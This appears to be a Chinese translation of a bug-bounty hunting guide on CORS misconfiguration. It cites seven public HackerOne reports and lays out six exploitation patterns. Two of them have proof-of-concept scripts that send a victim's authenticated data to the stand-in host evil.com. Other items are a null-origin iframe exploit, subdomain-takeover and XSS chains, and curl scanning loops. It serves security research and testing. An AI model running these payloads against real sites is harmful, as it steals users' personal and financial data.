> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-cors.md](../../disclosed-reports/hunt-cors.md)

# 已公开披露报告：CORS 错误配置

模式库基于公开漏洞赏金报告构建。**以下引用的 7 篇**均可点击且内容经核实；其余模式来自公开披露和 OWASP 指南的操作者知识。本技能的 `report_count` 此前在没有支撑语料库的情况下断言，现按本目录 README 的约定，核对为实际引用的数量（7）。

---

## 引用公开示例

### 反射任意源并携带凭据 → 已认证跨源读取

- **来源：** 一个旅游预订网站的 API 在启用凭据的情况下反射任意 `Origin`，泄露账户数据（<https://hackerone.com/reports/426165>，$550）；一家网络厂商的客户门户允许来自其自身域之外的跨域请求，足以读取用户信息或强制操作（<https://hackerone.com/reports/430249>）；一个游戏平台的支持站点以同样方式泄露用户邮箱地址和 ID（<https://hackerone.com/reports/317391>，$500）。
- **模式形态：** 响应将请求的 `Origin` 回显到 `Access-Control-Allow-Origin`，同时发送 `Access-Control-Allow-Credentials: true`。受害者访问的任何页面都能携带其 cookie 读取已认证响应。
- **关键技巧：** 携带有效会话发送 `Origin: https://evil.example`，寻找反射*以及*凭据响应头。也测试预检（`OPTIONS`）：宽松的预检意味着非简单请求同样能送达。
- **为何重要：** 证明是响应体包含受害者自己的数据，且从攻击者源获取，除加载页面外无需任何用户交互。

### 存在但可绕过的 CORS 过滤器

- **来源：** 一个国防项目的 REST API 无需认证即可暴露注册用户数据；CORS 策略虽已“配置”但可被绕过（<https://hackerone.com/reports/768151>）。
- **模式形态：** 源检查采用子串/后缀匹配（`endsWith`、`includes`、未锚定的正则）或信任 `null` 源，因此 `attacker-target.example` 或沙箱 iframe 能通过。存在 CORS 策略并不证明策略有效。
- **关键技巧：** 针对白名单枚举绕过形式：`https://target.example.evil.example`、`https://evil-target.example`、来自沙箱 iframe 的 `null`，以及重复的 `Origin` 请求头。
- **为何重要：** 项目常仅因策略存在就将“CORS 错误配置”作为信息级关闭；绕过才是让它值得付费的关键。

### CORS 加上过度返回数据的端点（能拿到赏金的利用链）

- **来源：** 一个 API 服务器返回的个人数据超出 UI 需求，而 CORS 错误配置让任意源都能读取；两者结合后，点击攻击者 URL 一次即可泄露用户个人资料（<https://hackerone.com/reports/924951>）。
- **模式形态：** 两个低严重性问题组合：端点返回调用方并非严格需要的 PII 或权益数据，CORS 又让任意源读取响应。单独任一都较弱；合在一起就是完整的跨源数据窃取。
- **关键技巧：** 对比 API 响应与 UI 渲染的内容。多余字段（邮箱、电话、内部 ID、套餐/权益数据）就是 payload；然后确认同一端点上的 CORS 反射。
- **为何重要：** 这才是能获得赏金而非被研判为信息级的形态。

### 内部、广告和管理门户上的 CORS

- **来源：** 一个广告门户的 CORS 错误配置暴露了已登录用户的 ID 和用户名（<https://hackerone.com/reports/1006524>）；一个营销情报 API 端点跨源泄露付费墙/权益数据（<https://hackerone.com/reports/769058>）。
- **模式形态：** 次要产品面（广告管理、分析、计费、付费墙 API）有自己的 CORS 策略，由不同团队编写，通常是整个资产中最宽松的。
- **关键技巧：** 挖掘二线主机而非主应用：`ads.`、`partner.`、`api-internal.`、`billing.`，以及 UI 以 `credentials: include` 调用的端点。
- **为何重要：** 高价值信号且测试不足；这些门户背后的数据即使不是 PII 也属于业务敏感信息。

## 模式 1：反射任意源 + 凭据 → 完整 PII 外泄（高危，$3,000）

**端点：** `GET /api/v1/user/profile`

**测试请求：**

```http
GET /api/v1/user/profile HTTP/1.1
Host: target.com
Origin: https://evil.com
Cookie: session=valid_token
```

**易受攻击的响应：**

```http
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
```

**PoC JavaScript（托管在 evil.com 上）：**

```javascript
fetch('https://target.com/api/v1/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://evil.com/log?data=' + btoa(JSON.stringify(d))));
```

**影响：** 任意网站都能读取受害者的个人资料，包括邮箱、电话、地址和财务数据。

---

## 模式 2：通过沙箱 iframe 绕过 Null 源（中危，$1,500）

**端点：** `GET /api/v2/account/balance`

**对 `Origin: null` 的易受攻击响应：**

```
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

**通过沙箱 iframe 利用：**

```html
<iframe sandbox="allow-scripts" srcdoc='<script>
  fetch("https://target.com/api/v2/account/balance", {credentials: "include"})
    .then(r => r.json())
    .then(d => top.postMessage(d, "*"));
</script>'></iframe>
<script>
  window.addEventListener("message", e => {
    fetch("https://evil.com/steal?d=" + encodeURIComponent(JSON.stringify(e.data)));
  });
</script>
```

---

## 模式 3：子域正则绕过（高危，$2,500）

**服务端正则：** `/^https?:\/\/.*\.target\.com$/`（未正确锚定）

**绕过：** `Origin: https://evil.target.com.attacker.com`

该正则匹配源字符串中任意位置的 `.target.com` 子串。

**修复：** 使用精确的子域白名单，而不是包含 `.*` 的正则。

---

## 模式 4：子域接管 + CORS 利用链（严重，$10,000）

**完整利用链：**

1. 发现悬空 CNAME：`static.target.com → target-static.s3.amazonaws.com`（存储桶未被认领）
2. 注册 S3 存储桶 `target-static` → 控制 `static.target.com`
3. `static.target.com` 位于 CORS 受信任源列表
4. 在 `https://static.target.com/poc.html` 托管 CORS 利用代码
5. 利用成功 → 读取已认证的 `/api/v1/payments` 端点

**影响：** 从受信任子域窃取带凭据访问的数据。严重级别的利用链。

---

## 模式 5：内部管理 API 上的 CORS（高危，$4,000）

**端点：** `GET /internal/api/admin/users`（本应仅通过网络 ACL 在内部访问）

**错误配置：** 为 `*.target.com` 反射源，包括存在存储型 XSS 的 `beta.target.com`。

**利用链：**

1. `beta.target.com` 上的存储型 XSS
2. XSS payload 向 `/internal/api/admin/users` 发起 CORS 请求
3. 返回完整的管理员用户列表

---

## 模式 6：PUT/DELETE 预检绕过（中危，$1,200）

**使用 CORS 绕过的简单请求：** 有些端点接受 `text/plain` 内容类型（不触发预检），却将其解析为 JSON。

```http
POST /api/admin/users/delete HTTP/1.1
Origin: https://evil.com
Content-Type: text/plain

{"userId": "victim123"}
```

服务器尽管收到 `text/plain` 仍按 JSON 处理，无需预检。

---

## 工具参考

```bash
# corsy
pip3 install corsy
corsy -u https://target.com -t 10 --headers "Cookie: session=TOKEN"

# nuclei CORS
nuclei -u https://target.com -t cors-misconfiguration.yaml

# Manual bulk scan
while read url; do
  result=$(curl -sI "$url" \
    -H "Origin: https://evil.com" \
    -H "Cookie: session=$SESSION" | grep -i "access-control-allow-origin")
  [ -n "$result" ] && echo "$url: $result"
done < recon/target/api-endpoints.txt

# Test null origin
curl -sI https://target.com/api/me \
  -H "Origin: null" \
  -H "Cookie: session=TOKEN" | grep -i "access-control"
```
